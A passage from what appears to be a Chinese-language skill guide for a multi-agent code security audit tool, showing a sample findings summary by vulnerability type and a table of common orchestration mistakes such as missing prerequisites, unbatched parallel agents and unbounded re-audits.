  ├─ 🟠 HIGH:      21
  ├─ 🟡 MEDIUM:    12
  └─ ⚪ LOW:        3

────────────────────────────────────────────
  📋 按类型分布
────────────────────────────────────────────
  SCA (组件漏洞)      12  🔴3 🟠5 🟡4
  SQL注入              8  🔴3 🟠3 🟡2
  XSS                 11  🟠4 🟡7
  反序列化              3  🔴2 🟠1
  SSRF/命令注入         6  🔴1 🟠3 🟡2
  越权                 15  🔴3 🟠8 🟡4

────────────────────────────────────────────
  ⚠️ 未覆盖项 (6 条 — 受预算限制)
────────────────────────────────────────────
  POST /myapp/api/device/import  | sqli   (pending)
  GET  /myapp/api/report/detail  | authz  (pending)
  ...

────────────────────────────────────────────
  📁 产出文件
────────────────────────────────────────────
  .claude/audit/findings/sca.json      (~85 KB)
  .claude/audit/findings/sqli.json     (~45 KB)
  .claude/audit/findings/xss.json      (~36 KB)
  .claude/audit/findings/deser.json    (~22 KB)
  .claude/audit/findings/ssrf.json     (~28 KB)
  .claude/audit/findings/authz.json    (~52 KB)
  .claude/audit/coverage.json          (~180 KB)

────────────────────────────────────────────
  💰 Token 消耗
────────────────────────────────────────────
  已消耗: 168,432 / 200,000 (84%)
  → 下一步: /audit-coverage 查看覆盖率
  → 或: /audit-export 导出审计报告
```

## Common Mistakes

| 错误 | 正确做法 |
|------|----------|
| graph.json 或 routes.json 不存在仍执行 | 必须检查前置条件，缺失则引导执行对应 Skill |
| 6 个 Agent 串行执行 | 全部从独立裁剪的上下文启动，并行调度 |
| 统一模型时 6 Agent 全量并行 | 同模型并发有 API 限流风险，应启用分批策略 (每批 2-3 个，间隔 30s) |
| 所有审计类型都用同一模型 | SCA 用 Haiku 足够，SQL注入/越权/反序列化需 Opus 深度推理 |
| 子 Agent 调用不传 model 参数 | 按用户配置传入对应模型: `agent(prompt, { model: "opus" })` |
| 子 Agent prompt 包含全量代码 | 主 Agent 必须裁剪，每个 Agent ≤3 万字符 |
| 不去重导致同一漏洞重复报告 | 按 (file, line, type) 去重，受影响路由合并 |
| 覆盖率计算忽略 n/a | n/a = 该路由不适用此漏洞类型，不计入分母 |
| 补审无限循环 | 最多 2 轮补审，每轮 ≤10 条 |
| 超出预算不标记 | skipped 项必须在 coverage.json 中记录原因 |
| 用户未指定模型时不询问 | Phase 0 必须让用户选择模型分配策略 |
